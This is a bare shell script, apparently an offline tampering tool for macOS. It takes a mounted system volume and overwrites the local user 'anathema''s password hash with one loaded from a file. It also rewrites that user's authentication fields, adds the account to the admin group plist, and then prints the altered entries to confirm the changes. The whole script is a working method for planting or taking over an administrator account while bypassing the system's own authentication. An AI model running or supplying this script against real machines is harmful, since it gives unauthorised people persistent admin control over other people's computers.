#!/bin/sh
MP=$1; W=$(dirname $0)
N="$MP/private/var/db/dslocal/nodes/Default"
P="$N/users/anathema.plist"; G="$N/groups/admin.plist"
/usr/bin/plutil -replace ShadowHashData -array "$P"
/usr/bin/plutil -insert ShadowHashData.0 -data "$(/bin/cat $W/shd.b64)" "$P"
/usr/bin/plutil -replace authentication_authority -array "$P"
/usr/bin/plutil -insert authentication_authority.0 -string ";ShadowHash;HASHLIST:<SALTED-SHA512-PBKDF2>" "$P"
/usr/bin/plutil -replace passwd -array "$P"
/usr/bin/plutil -insert passwd.0 -string "********" "$P"
UUID=$(/usr/bin/plutil -extract generateduid.0 raw "$P" 2>/dev/null); echo "uuid $UUID"
if ! /usr/bin/plutil -p "$G" | /usr/bin/grep -q '"anathema"'; then
  /usr/bin/plutil -insert users.0 -string anathema "$G" 2>&1 || { /usr/bin/plutil -replace users -array "$G"; /usr/bin/plutil -insert users.0 -string anathema "$G"; }
  [ -n "$UUID" ] && /usr/bin/plutil -insert groupmembers.0 -string "$UUID" "$G" 2>&1
fi
/usr/sbin/chown root:wheel "$P" "$G"; /bin/chmod 600 "$P"
/usr/bin/plutil -p "$P" 2>&1 | /usr/bin/grep -A2 -E "ShadowHashData|authentication" | /usr/bin/head -8
/usr/bin/plutil -p "$G" 2>&1 | /usr/bin/grep -A3 '"users"' | /usr/bin/head -5
/bin/sync; echo "SYNC DONE"
